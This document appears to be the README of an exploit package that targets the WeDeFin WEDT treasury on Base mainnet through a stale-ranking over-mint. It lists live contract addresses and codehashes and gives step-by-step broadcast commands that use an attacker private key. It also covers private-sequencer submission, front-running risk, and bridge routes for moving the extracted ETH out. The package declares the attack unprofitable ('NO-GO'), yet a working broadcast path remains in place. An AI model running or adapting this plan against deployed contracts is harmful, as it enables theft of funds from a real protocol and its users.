# EX-61 broadcast package — WeDeFin stale `totalRankSum` WEDT over-mint (Base)

> **Verdict: NO-GO (category `no_go`).** The over-mint is live at Base block
> **73,555,784** (`totalRankSum = 1,358,715`; sum of ranked scores `= 5,947,942`;
> top score `= 4,181,242`), and the top-ranked holder could net ~$0.0317 from
> `depositRewardFee` + `redeem`. But the top-ranked account is a third-party EOA
> (`0xCe70...45e3`) and not attacker-controlled. A fresh unprivileged account must
> create a Pro portfolio and make 10 timestamp-separated deposits (9 points gives
> score 0); at live Base gas price `6,000,000` wei the fresh path costs
> **20,003,768 gas = 120,022,608,000,000 wei ($0.17750)** against a gross over-mint
> of only **21.86e12–22.27e12 wei (~$0.0323–$0.0329)**, for a **net loss of
> ~-$0.145**. Ethereum and Arbitrum fresh forks are also net negative. Total ETH
> behind all three WEDT treasuries is only ~0.00008935 ETH (~$0.132). **Do not
> broadcast.**

## Addresses (Base mainnet, chain ID 8453)

| Role | Address |
|---|---|
| WEDXManager / AssetManager | `0xd0cEFCeaa5743F8c5232A8BF03CdEfB72dA1310E` |
| WEDXTreasury / WEDT | `0x9b2AE23A9693475f0588E09e814d6977821c1492` |
| DeployerPro (V1.5 factory) | `0xe68bf377f1F702c92e7104882d73Db7Ea94D9b45` |
| WEDXRanker | `0x0E36533C6ce1252F790d95e3EcA95Aa19518CaC9` |
| WEDXGroup | `0x7868cF31E125c671f11c1B5d68BCfB5973DD3886` |
| USDC | `0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913` |
| RebalanceActor (ranked EIP-7702 EOA) | `0x6ffd165031D3bCFd87dB3Bc52293015e31ACB31c` |
| Top-ranked EOA (not attacker-controlled) | `0xCe700A0D5D4D423fcC1e7BE8faDd9025edFE45e3` |
| Owner Safe (2/3) | `0x383Ea62B67FE18cF201e065DB93Cb830D2cD3677` |

Explorer links (Base):
- Treasury: https://basescan.org/address/0x9b2AE23A9693475f0588E09e814d6977821c1492
- Manager: https://basescan.org/address/0xd0cEFCeaa5743F8c5232A8BF03CdEfB72dA1310E
- Factory: https://basescan.org/address/0xe68bf377f1F702c92e7104882d73Db7Ea94D9b45
- Top-ranked EOA: https://basescan.org/address/0xCe700A0D5D4D423fcC1e7BE8faDd9025edFE45e3

## Files

- `script/EX61WeDefinOvermint.s.sol` — no-dependency Foundry script. Reads
  `PRIVATE_KEY` and `ACTION` (`setup|deposit|rank|extract|simulate`) from env.
  `DRY_RUN=1` (default) with `ACTION=simulate` impersonates a fresh attacker on a
  local fork (funded USDC from a Base Uniswap V3 pool via `vm.prank`) and executes
  the full path; `DRY_RUN=0` uses `vm.startBroadcast(pk)` for one action per run.
- `run.sh` — preflight + Base chain-id check + live codehash checks + stale-state
  check + dry-run default (no PRIVATE_KEY needed) + double confirmation gates for
  `--broadcast`. `--broadcast` requires `ACTION`, `PRIVATE_KEY`,
  `CONFIRM_BROADCAST=YES_I_UNDERSTAND`, and `ACKNOWLEDGE_NO_GO=YES_I_UNDERSTAND_NO_GO`.
- `submit.sh` — wrapper delegating to `run.sh --broadcast` with identical gates.
- `unsigned_tx.json` — unsigned example txs for `createProPortfolio()`,
  `depositRewardFee()` and `redeem(uint256)` at pinned state (chain 8453).
- `calldata.txt` — human-readable selectors/calldata examples.
- `foundry.toml` — solc 0.8.20, cancun, via_ir.

## Environment variables (names only)

```
RPC_URL                # required Base mainnet read RPC (chain id 8453)
BROADCAST_RPC_URL      # optional broadcast RPC, default https://mainnet.base.org
PRIVATE_KEY            # broadcast only; never required for --dry-run; never commit
ACTION                 # broadcast: setup | deposit | rank | extract
ATTACKER_ADDRESS       # optional dry-run display/override; defaults to 0x...BEEF1234
CONFIRM_BROADCAST      # must equal YES_I_UNDERSTAND for --broadcast
ACKNOWLEDGE_NO_GO      # must equal YES_I_UNDERSTAND_NO_GO for --broadcast
IDENTITY_ADDRESS       # optional broadcast safety check == vm.addr(PRIVATE_KEY)
DRY_RUN                # internal default 1; broadcast sets 0
```

No key or key-bearing URL is stored in this package. Load secrets locally with
`set -a; . ./.env; set +a` and override `RPC_URL` with a full Base read RPC.

## Exact commands

From this `broadcast/` directory:

```bash
# 1. Dry-run (default; no broadcast; no PRIVATE_KEY required).
export RPC_URL="<base-mainnet-rpc>"
./run.sh --dry-run

# 2. Broadcast — NOT RECOMMENDED / NO-GO. Fresh path is net-negative at live gas
#    and all-in profit is < $5. Only with explicit double acknowledgement:
export PRIVATE_KEY="<attacker-key-in-env>"
export BROADCAST_RPC_URL="https://mainnet.base.org"   # direct Base sequencer
export CONFIRM_BROADCAST="YES_I_UNDERSTAND"
export ACKNOWLEDGE_NO_GO="YES_I_UNDERSTAND_NO_GO"

# 2a. Setup Pro portfolio + approve USDC + 1 USDC first deposit
ACTION=setup ./run.sh --broadcast

# 2b. Nine more timestamp-separated deposits (one per run; wait for next block)
for i in 1 2 3 4 5 6 7 8 9; do
  sleep 3
  ACTION=deposit ./run.sh --broadcast
done

# 2c. Rank the portfolio (10 performance points)
ACTION=rank ./run.sh --broadcast

# 2d. Extract (two txs: depositRewardFee{value:X} then redeem(minted))
ACTION=extract ./run.sh --broadcast
```

Expected dry-run output (at Base block 73,555,784 / head ~73,564,653):

```
EX-61 preflight
  chain_id=8453 block=...
  totalRankSum=1358715 topScore=4181242 topAccount=0xCe700A...45e3 (score>T stale=true)
  treasury_eth_wei=36479117260974 supply_wedt_wei=21635406502145139
  treasury_usd~=0.05395; fresh max gross ~=0.03233 USD; fresh setup gas ~=20003768 -> gas cost ~=0.17750 USD; net ~=-0.14518 USD
  NO-GO: fresh path net negative; top-ranked account is third-party EOA; total 3-chain treasury ~$0.132.
  mode=DRY_RUN: running local fork simulation of fresh path...
  ... freshScore ~4516896, gross ~22.27e12 wei, gas ~20.0M, net negative ...
DRY-RUN complete. No transaction broadcast.
```

## Preflight checks and abort conditions

1. `RPC_URL` missing or chain id ≠ 8453.
2. Runtime codehash mismatch on Base:
   - Treasury `0x74549155f2e0086f925c1517dcb1e45e0f6c3e4d4f6204bdf32d3eb249b75df3`
   - Manager `0x82ac721ec1079f1eee445bad0df0e6cca425ccf8e3155c470031ff7fe269dbba`
   - Factory `0x71e307042c8e2735b7b5cb14551c2d711b8e7cc78d400a672bd4644bb24ecf15`
   - Ranker `0x341fc73777f335f6939dd2a3bac3aa737b3bd294ec9d66edef0b6e1bb0f6b06f`
3. `topScore <= totalRankSum` or `treasury ETH == 0` → state fixed/empty; abort.
4. `--broadcast` without `PRIVATE_KEY`, `ACTION`, `CONFIRM_BROADCAST=YES_I_UNDERSTAND`,
   or `ACKNOWLEDGE_NO_GO=YES_I_UNDERSTAND_NO_GO` → abort. If `IDENTITY_ADDRESS` is
   set it must equal `cast wallet address --private-key` output (do not echo key).
5. `BROADCAST_RPC_URL` chain id ≠ 8453 → abort.
6. Script `extract` aborts if caller score is 0 or ≤ `totalRankSum`, or if the
   calculated `X = treasuryBalance * totalRankSum / score` would make the caller's
   minted WEDT exceed the treasury ETH balance (overflow guard).

## Private mempool / MEV route (Base)

- Base is an OP Stack L2 with a centralized sequencer and **no public mempool**.
  Flashbots Protect and MEV Blocker are Ethereum-mainnet services with no
  documented Base private endpoint. Submit directly to the Base sequencer RPC
  `https://mainnet.base.org` (default `BROADCAST_RPC_URL`) or a private
  provider/own node (`cast send --rpc-url "$BROADCAST_RPC_URL" ...`). The included
  script uses `--rpc-url "$BROADCAST_RPC_URL" --broadcast`.
- Copycat/front-run: `depositRewardFee` is permissionless and mints WEDT to every
  ranked address, not only the caller. A searcher who sees the tx can race a
  `redeem` for any ranked address they control, competing for treasury ETH. There
  is no public pending-tx surface on Base, but the sequencer/RPC operator sees the
  tx; use direct sequencer/private RPC. Because `depositRewardFee` and `redeem` are
  two separate EOA transactions, a competing ranked holder could redeem between
  them; atomicity would require an EIP-7702/4337 smart account as the ranked
  owner. This race/ordering risk is only relevant to the tiny holder-only profit;
  fresh path is uneconomic anyway.

## Cross-chain funding / repatriation / gas token

- Base gas token is ETH. Treasury ETH → Base ETH via Relay (live quote at
  2026-12-22T01:20Z): 0.001 ETH -> 0.0009855900 ETH (fee 0.0000144100 ETH =
  $0.0213, 1.44%, ~1 s, min out 0.0009489261 ETH); 0.01 ETH -> 0.0099792900 ETH
  (fee $0.0306, 0.21%, ~1 s). Fallback canonical Base L1StandardBridge
  `0x3154Cf16ccdb4C6d922629664174b904d80F2C35` → Base L2StandardBridge
  `0x4200000000000000000000000000000000000010` (minutes, L1 gas; withdrawal
  7-day challenge via OptimismPortal `0x49048044D57e1C92A77f79988d21Fa8fAF74E97e`).
- Base ETH → Ethereum ETH via Relay (live): 0.001 ETH -> 0.0009829352 ETH (fee
  0.0000170648 ETH = $0.0252, 1.71%, ~5 s, min out 0.0009463700 ETH); 0.00003 ETH
  -> 0.0000131292 ETH (fee $0.02496, 56.24%, ~5 s). Fallback canonical L2→L1
  withdrawal (7-day challenge) or CEX.
- Base profit asset is ETH; no USDC swap is needed for profit, but the fresh path
  needs ~1 USDC principal (Base USDC acquired by swapping ETH on Base or bridging
  USDC). Bridge/swap cost (~$0.02–$0.03) exceeds any possible gross profit
  (~$0.03–$0.06) and is not economically recoverable. Full details:
  `../evidence/funding_exit_routes.md`.

## Rollback / exit plan if the first tx lands but the second fails

- `depositRewardFee{value:X}` landing adds `X` to the treasury and mints WEDT
  pro-rata to all 7 ranked addresses. If `redeem` fails or is not sent, the
  attacker's WEDT remains in its wallet (redeemable later if treasury still has
  ETH), but the `X` ETH is irreversibly in the treasury and other ranked accounts
  can redeem their minted WEDT first. There is no cancel/revert.
- Fresh setup: USDC deposits are held by the attacker's Pro vault; withdrawal
  mechanics/timelock were not exhaustively verified. Treat the 1 USDC principal as
  at risk for worst-case accounting. Do not broadcast; worst-case loss including
  gas/fees is ~$1.18 on Base (~$2.17 Ethereum, ~$1.42 Arbitrum), plus bridge fees.
